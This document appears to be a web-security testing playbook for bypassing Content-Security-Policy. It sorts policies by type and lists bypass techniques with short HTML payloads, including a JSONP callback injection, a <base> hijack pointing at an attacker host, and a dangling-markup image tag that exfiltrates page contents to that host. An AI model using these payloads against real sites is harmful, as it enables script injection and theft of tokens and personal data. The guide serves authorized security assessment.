# CSP Bypass Playbook

Content-Security-Policy restricts where scripts/resources load from. An XSS behind a
CSP is only exploitable if the policy has a gap. **Read the policy first**, classify
it, then pick the matching bypass.

> Sources (community, verify against the live policy):
> [Defeating CSP with JSONP/Angular/gadgets](https://payloadplayground.com/blog/csp-bypass-techniques),
> [Everything about CSP](https://brackish.io/blog/everything-you-ever-wanted-to-know-about-content-security-policy/),
> [Jorian Woltjer's CSP chapter](https://book.jorianwoltjer.com/web/client-side/cross-site-scripting-xss/content-security-policy-csp),
> [1000 ways to break CSP](https://instatunnel.my/blog/content-security-policy-bypass-1000-ways-to-break-your-csp).
> Gadget lists: cspbypass.com.

---

## Step 0 — Read and classify the policy

Grab `Content-Security-Policy` from the response (or `<meta http-equiv>`). Evaluate it
with Google's **CSP Evaluator** (csp-evaluator.withgoogle.com). Classify
`script-src` (the one that matters most for XSS):

- **No CSP / `script-src` missing / `default-src *`** → no protection; normal XSS.
- **Allowlist of hosts** (`script-src 'self' *.cdn.com`) → look for JSONP/gadgets on
  allowed hosts, `'self'`-hosted upload/callback, open redirects on allowed hosts.
- **`'unsafe-inline'` present** → inline script allowed; normal inline XSS works.
- **`'unsafe-eval'` present** → `eval`/`Function`/`setTimeout(str)` work; helps CSTI &
  gadgets.
- **Nonce-based** (`'nonce-XYZ'`) → need to steal/predict the nonce or find a gadget.
- **`'strict-dynamic'`** → host allowlist is ignored; need a trusted-script gadget.
- **Hash-based** (`'sha256-...'`) → only exact scripts; need a gadget or a non-script
  sink.

Also note `base-uri`, `object-src`, `form-action`, `connect-src`, `img-src` — their
absence enables several bypasses below.

---

## Bypass families

### 1. JSONP on an allowlisted host ★
If `script-src` allows a host that exposes a **JSONP** endpoint (callback param
reflected into JS with a JS content-type), call it and control the callback.
```html
<script src="https://allowed.example/api/jsonp?callback=alert(1)//"></script>
```
Common targets: Google (`accounts.google.com/o/oauth2/revoke?callback=`), other big
CDNs/APIs historically. Use cspbypass.com's gadget list, then **verify the endpoint
still works** — many are patched.

### 2. `strict-dynamic` gadget propagation ★
`'strict-dynamic'` means "any script a trusted script creates is also trusted." If a
nonced/trusted script reads DOM content and does `document.createElement('script')`
+ `.src = <attacker-controlled>` (or `.text = ...`), your injected data inherits
trust. Find such a loader (common in tag managers, module loaders, AMP-like code) and
feed it your URL/code via the DOM node it reads.

### 3. `base-uri` missing → `<base>` hijack ★
If the page loads scripts by **relative** URL and `base-uri` is unset, inject
`<base href="//‹YOUR-HOST›">`. Subsequent relative `<script src="app.js">` now loads
from your host. (`03` §F5/H5.)
```html
<base href="//‹YOUR-HOST›/">
```

### 4. Allowlisted-host primitives
- **Upload-to-allowed-origin:** if `'self'` (or an allowed host) lets you upload a
  `.js`/HTML/polyglot that's served same-origin, load it as a script.
- **Open redirect on an allowed host:** `script-src 'self'` + a same-origin open
  redirect to your JS can sometimes load external script (browser-dependent; path-
  based redirects on allowed hosts chained with a hosted file).
- **Angular/AngularJS on an allowed host:** if an old AngularJS is allowlisted, use a
  CSTI gadget to execute (`08`). `ng-csp` / sandbox-escape payloads.

### 5. Nonce attacks
- **Nonce reuse:** the same nonce across responses/pages → reuse it in your injected
  `<script nonce=...>`.
- **Nonce leakage:** nonce present in a readable location (another injection, a cached
  copy, `script` tag you can read via dangling markup / CSS) → copy it.
- **CRLF injection → inject your own CSP/nonce:** if you can split response headers,
  set a `Content-Security-Policy` with a nonce you know, or strip CSP entirely.
- **Markup-reuse:** `<script nonce>` tags are often dynamically generated; an HTML
  injection that lands *inside* a legitimately-nonced block can inherit it in some
  parsers (rare; test).

### 6. `'unsafe-eval'` / CSTI
With `'unsafe-eval'`, template-injection and `eval`-based gadgets execute. Combine
with AngularJS/Vue CSTI (`08`) for full execution even under a host allowlist.

### 7. Dangling-markup & scriptless exfiltration (when script truly can't run)
If every script path is blocked, you can still **exfiltrate** (CSRF tokens, PII,
nonce) with:
- **Dangling markup:** `<img src='//‹YOUR-HOST›/log?` swallows following HTML until the
  next quote. Blocked by strict `img-src`/`connect-src` + `base-uri 'none'` +
  `form-action 'self'`.
- **CSS attribute-selector exfil** (`03` §F2) if `style-src` allows your CSS.
- **Form-action hijack** if `form-action` is unset (`03` §F4).

### 8. `report-uri`/`report-to` as an oracle
Sometimes useful to confirm which resources would load (violation reports reveal the
policy's edges). Minor, but handy during recon.

---

## Decision flow

```
Read policy → CSP Evaluator
 ├─ 'unsafe-inline'?            → inline XSS as normal
 ├─ 'unsafe-eval'?             → eval/Function/CSTI gadgets
 ├─ host allowlist?            → JSONP / upload / open-redirect / Angular on allowed host
 ├─ 'strict-dynamic'?          → find a trusted-script loader gadget
 ├─ nonce?                     → reuse / leak / CRLF-inject
 ├─ base-uri missing?          → <base> hijack of relative scripts
 ├─ object-src missing?        → <object data=…>/plugin vectors (legacy)
 └─ truly strict?              → scriptless exfil (dangling markup / CSS / form-action)
```

**A truly strict, well-formed policy** — `script-src 'nonce-RANDOM' 'strict-dynamic';
object-src 'none'; base-uri 'none'; form-action 'self'` with no gadget — defeats most
XSS. When you can't beat it, report the XSS *and* note CSP blocked escalation; that's
still a valid (lower-severity) finding, and the CSP strength is itself worth noting.
